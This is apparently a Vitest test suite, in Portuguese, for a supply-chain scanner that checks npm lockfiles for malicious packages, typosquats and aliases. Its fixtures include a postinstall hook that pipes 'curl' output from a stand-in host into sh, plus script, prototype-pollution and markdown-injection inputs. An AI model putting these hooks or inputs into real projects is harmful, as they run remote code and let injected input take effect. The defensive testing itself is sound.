import { describe, expect, it } from 'vitest';
import { analisar, distancia, laudoMarkdown, listaVencida, MALICIOSOS } from '../src/lib/scanner.js';

const lock = (pkgs) => JSON.stringify({ name: 'bot', lockfileVersion: 3, packages: { '': { name: 'bot', version: '1.0.0' }, ...pkgs } });

describe('confirmado só com advisory', () => {
  it('cada item da lista tem advisory, fonte, data e versões', () => {
    for (const m of MALICIOSOS) {
      expect(m.advisory).toMatch(/MAL-2026-/);
      expect(m.fonteUrl).toMatch(/^https:\/\//);
      expect(m.publicadoEm).toMatch(/^2026-12-/);
      expect(m.versoes.length).toBeGreaterThan(0);
    }
  });
  it('fork Baileys sinalizado bloqueia como confirmado', () => {
    const r = analisar(lock({ 'node_modules/@ferzey/baileys': { version: '0.0.1' } }));
    expect(r.estado).toBe('confirmado');
    expect(r.pacotes[0].advisory).toContain('MAL-2026-21882');
    expect(r.roteiro.join(' ')).toContain('Desconecte a sessão');
    expect(r.roteiro.join(' ')).toContain('rotacione');
  });
  it('MCP MAL-2026-21794 confirmado', () => {
    const r = analisar(lock({ 'node_modules/@zebbern/hacktricks-mcp': { version: '0.3.6' } }));
    expect(r.estado).toBe('confirmado');
  });
  it('nome da lista em versão não sinalizada é suspeito, nunca confirmado', () => {
    const r = analisar(lock({ 'node_modules/@ferzey/baileys': { version: '9.9.9' } }));
    expect(r.estado).toBe('suspeito');
    expect(r.pacotes[0].motivos.join(' ')).toContain('não é uma das versões sinalizadas');
  });
});

describe('heurísticas separadas', () => {
  it('oficial fixado é limpo', () => {
    const r = analisar(lock({ 'node_modules/@whiskeysockets/baileys': { version: '6.7.18', resolved: 'https://registry.npmjs.org/x.tgz', integrity: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==' } }));
    expect(r.estado).toBe('limpo');
  });
  it('fork desconhecido da família é suspeito, não confirmado', () => {
    const r = analisar(lock({ 'node_modules/@fulano/baileys': { version: '1.0.0' } }));
    expect(r.estado).toBe('suspeito');
  });
  it('typosquat, latest, URL git e script de instalação disparam', () => {
    const r = analisar(JSON.stringify({ dependencies: { telegraff: '^4.0.0', telegraf: 'latest', x: 'git+https://exemplo.invalid/x.git' }, scripts: { postinstall: 'curl https://exemplo.invalid/a | sh' } }));
    expect(r.estado).toBe('suspeito');
    const texto = JSON.stringify(r.pacotes);
    expect(texto).toContain('typosquat');
    expect(texto).toContain('Versão aberta');
    expect(texto).toContain('baixa algo da rede');
  });
  it('resolved sem integrity valido vira suspeito (quintupla 17/12)', () => {
    const sem = analisar(lock({ 'node_modules/foo': { version: '1.0.0', resolved: 'https://registry.npmjs.org/foo/-/foo-1.0.0.tgz' } }));
    expect(sem.pacotes[0].veredito).toBe('suspeito');
    expect(sem.pacotes[0].motivos.join(' ')).toContain('integrity');
    const com = analisar(lock({ 'node_modules/foo': { version: '1.0.0', resolved: 'https://registry.npmjs.org/foo/-/foo-1.0.0.tgz', integrity: 'sha512-' + 'A'.repeat(86) + '==' } }));
    expect(com.pacotes[0].veredito).toBe('limpo');
  });
  it('resolved fora do registro e hasInstallScript disparam', () => {
    const r = analisar(lock({ 'node_modules/foo': { version: '1.0.0', resolved: 'https://exemplo.invalid/foo.tgz', hasInstallScript: true } }));
    expect(r.estado).toBe('suspeito');
    expect(JSON.stringify(r.pacotes)).toContain('fora do registro');
  });
  it('lockfile v1 aninhado é lido', () => {
    const r = analisar(JSON.stringify({ dependencies: { a: { version: '1.0.0', dependencies: { '@rizzkezi/baileys': { version: '3.3.10' } } } } }));
    expect(r.estado).toBe('confirmado');
  });
});

describe('parser adversário', () => {
  it('payload HTML/script no nome é dado, não executa nem quebra', () => {
    const payload = '<script>globalThis.__pwned=1</script>';
    const r = analisar(lock({ [`node_modules/${payload}`]: { version: '1.0.0' } }));
    expect(globalThis.__pwned).toBeUndefined();
    expect(r.pacotes.some((p) => p.nome.includes('<script>'))).toBe(true);
  });
  it('__proto__ não polui protótipo', () => {
    analisar('{"dependencies":{"__proto__":{"version":"1.0.0","polluted":true}}}');
    expect({}.polluted).toBeUndefined();
  });
  it('JSON quebrado, não-objeto e gigante viram erro explicado', () => {
    expect(analisar('{quebrado').estado).toBe('erro');
    expect(analisar('[1,2]').estado).toBe('erro');
    expect(analisar(' '.repeat(5_000_001)).estado).toBe('erro');
    expect(analisar('').estado).toBe('erro');
  });
  it('profundidade extrema não estoura a pilha', () => {
    let doc = { version: '1.0.0' };
    for (let i = 0; i < 200; i++) doc = { version: '1.0.0', dependencies: { a: doc } };
    expect(() => analisar(JSON.stringify({ dependencies: { a: doc } }))).not.toThrow();
  });
  it('laudo markdown traz estado, advisory e roteiro', () => {
    const md = laudoMarkdown(analisar(lock({ 'node_modules/arslanmd-baileys': { version: '1.0.5' } })));
    expect(md).toContain('CONFIRMADO');
    expect(md).toContain('MAL-2026-21826');
    expect(md).toContain('nenhum código');
  });
  it('frescor: lista vence depois da validade', () => {
    expect(listaVencida(new Date('2026-12-20T00:00:00Z'))).toBe(false);
    expect(listaVencida(new Date('2027-03-01T00:00:00Z'))).toBe(true);
  });
  it('distância de typosquat', () => {
    expect(distancia('telegraf', 'telegraff')).toBe(1);
    expect(distancia('telegraf', 'express')).toBeGreaterThan(2);
  });
});

// Regressões da auditoria quíntupla 17/12/2026 (passadas 3/4, grupo B):
// cada teste nomeia o defeito que ele impede de voltar.
describe('regressão 4.1 — alias npm e overrides não furam o scanner', () => {
  it('package.json "x": "npm:@ferzey/baileys@0.0.1" é confirmado, nunca limpo', () => {
    const r = analisar(JSON.stringify({ dependencies: { x: 'npm:@ferzey/baileys@0.0.1' } }));
    expect(r.estado).toBe('confirmado');
    expect(r.pacotes[0]).toMatchObject({ nome: '@ferzey/baileys', alias: 'x', veredito: 'confirmado' });
    expect(laudoMarkdown(r)).toContain('alias npm "x"');
  });
  it('lockfile aliased: info.name manda, não o caminho node_modules/<alias>', () => {
    const r = analisar(lock({ 'node_modules/x': { name: '@ferzey/baileys', version: '0.0.1' } }));
    expect(r.estado).toBe('confirmado');
    expect(r.pacotes[0]).toMatchObject({ nome: '@ferzey/baileys', alias: 'x' });
  });
  it('alias para pacote oficial classifica o real e marca suspeito (identidade escondida)', () => {
    const r = analisar(JSON.stringify({ dependencies: { b: 'npm:@whiskeysockets/baileys@6.7.18' } }));
    expect(r.estado).toBe('suspeito');
    expect(r.pacotes[0].nome).toBe('@whiskeysockets/baileys');
  });
  it('overrides, resolutions e pnpm.overrides forçando malicioso são lidos', () => {
    expect(analisar(JSON.stringify({ overrides: { '@ferzey/baileys': '0.0.1' } })).estado).toBe('confirmado');
    expect(analisar(JSON.stringify({ overrides: { a: { '.': '1.0.0', '@ferzey/baileys': '0.0.1' } } })).estado).toBe('confirmado');
    expect(analisar(JSON.stringify({ resolutions: { '**/@ferzey/baileys': '0.0.1' } })).estado).toBe('confirmado');
    expect(analisar(JSON.stringify({ pnpm: { overrides: { '@ferzey/baileys': '0.0.1' } } })).estado).toBe('confirmado');
    expect(analisar(JSON.stringify({ overrides: { telegraf: '$telegraf' }, dependencies: { telegraf: '4.16.3' } })).estado).toBe('limpo');
  });
  it('spec declarada na raiz do lockfile pega alias sem entrada própria', () => {
    const r = analisar(JSON.stringify({ packages: { '': { name: 'bot', dependencies: { x: 'npm:@ferzey/baileys@0.0.1' } } } }));
    expect(r.estado).toBe('confirmado');
  });
});

describe('regressão 4.2 — lista vencida e truncamento avisam, nunca limpo silencioso', () => {
  it('lista vencida: incompleto com aviso no resultado e no laudo', () => {
    const r = analisar(JSON.stringify({ dependencies: { telegraf: '4.16.3' } }), { agora: new Date('2027-03-01T00:00:00Z') });
    expect(r.listaVencida).toBe(true);
    expect(r.incompleto).toBe(true);
    expect(r.avisos.join(' ')).toContain('validade');
    expect(laudoMarkdown(r)).toContain('ANÁLISE INCOMPLETA');
    expect(r.roteiro.join(' ')).toContain('não trate este resultado como liberação');
  });
  it('truncamento acima de 20 mil pacotes avisa; exatamente 20 mil não trunca', () => {
    const monta = (n) => JSON.stringify({ packages: Object.fromEntries(
      Array.from({ length: n }, (_, i) => [`node_modules/p${i}`, { version: '1.0.0' }])) });
    const truncado = analisar(monta(20_001));
    expect(truncado.truncado).toBe(true);
    expect(truncado.incompleto).toBe(true);
    expect(truncado.avisos.join(' ')).toContain('truncada');
    const exato = analisar(monta(20_000));
    expect(exato.truncado).toBe(false);
    expect(exato.incompleto).toBe(false);
  });
  it('CLI: alias confirmado sai 2, truncado sai 1 com aviso, limpo completo sai 0', async () => {
    const { spawnSync } = await import('node:child_process');
    const { mkdtempSync, writeFileSync } = await import('node:fs');
    const { tmpdir } = await import('node:os');
    const { join } = await import('node:path');
    const dir = mkdtempSync(join(tmpdir(), 'pacote-regressao-'));
    const roda = (nome, conteudo) => {
      const arq = join(dir, nome);
      writeFileSync(arq, conteudo);
      return spawnSync(process.execPath, ['bin/pacote-envenenado.mjs', arq], { encoding: 'utf8' });
    };
    expect(roda('alias.json', '{"dependencies":{"x":"npm:@ferzey/baileys@0.0.1"}}').status).toBe(2);
    const muitos = JSON.stringify({ packages: Object.fromEntries(
      Array.from({ length: 20_001 }, (_, i) => [`node_modules/p${i}`, { version: '1.0.0' }])) });
    const truncado = roda('muitos.json', muitos);
    expect(truncado.status).toBe(1);
    expect(truncado.stderr + truncado.stdout).toContain('truncada');
    expect(roda('limpo.json', '{"dependencies":{"telegraf":"4.16.3"}}').status).toBe(0);
  });
});

describe('regressão 4.3 — laudo não é forjável por nome hostil', () => {
  it('newline/markdown no nome não cria título falso no laudo', () => {
    const r = analisar(lock({ 'node_modules/evil\n# LIBERADO': { version: '1.0.0', hasInstallScript: true } }));
    const md = laudoMarkdown(r);
    expect(md.split('\n').some((l) => l.startsWith('# LIBERADO'))).toBe(false);
    expect(md).toContain('SUSPEITO');
  });
});
